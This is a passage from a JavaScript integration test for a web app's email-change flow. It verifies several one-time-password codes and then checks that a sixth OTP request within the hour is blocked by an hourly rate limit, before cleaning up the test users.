        const otpCode = (await fetchTestOtp(emails[i + 1], sRes.body?.code)) || (await fetchTestOtp(emails[i]));
        const vRes = await request(server)
          .post('/api/auth/verify-email-change')
          .send({
            userId: uid,
            otp: otpCode,
            currentEmail: emails[i],
            newEmail: emails[i + 1],
            username: uName,
          });
        expect(vRes.status).toBe(200);
      }

      // 6th OTP request within the same hour MUST be blocked by the hourly cap (5/hour)
      const sixthRes = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: uid,
          currentEmail: emails[5],
          newEmail: emails[6],
          username: uName,
          isUnverified: false,
        });
      expect(sixthRes.status).toBe(200);
      expect(sixthRes.body.success).toBe(false);
      expect(sixthRes.body.rateLimitExceeded).toBe(true);
      expect(String(sixthRes.body.error)).toMatch(/تم استنفاذ الحد المسموح|دقيقة|limit reached|minute/i);

      try {
        await request(server).post('/api/auth/delete-account').send({ userId: uid, username: uName, email: emails[5] });
      } catch {}
    });
  });

  afterAll(async () => {
    try {
      await request(server)
        .post('/api/test/reset')
        .send({ cleanAllTestUsers: true, cleanUsers: true, timestamp });
    } catch {}
  });
});


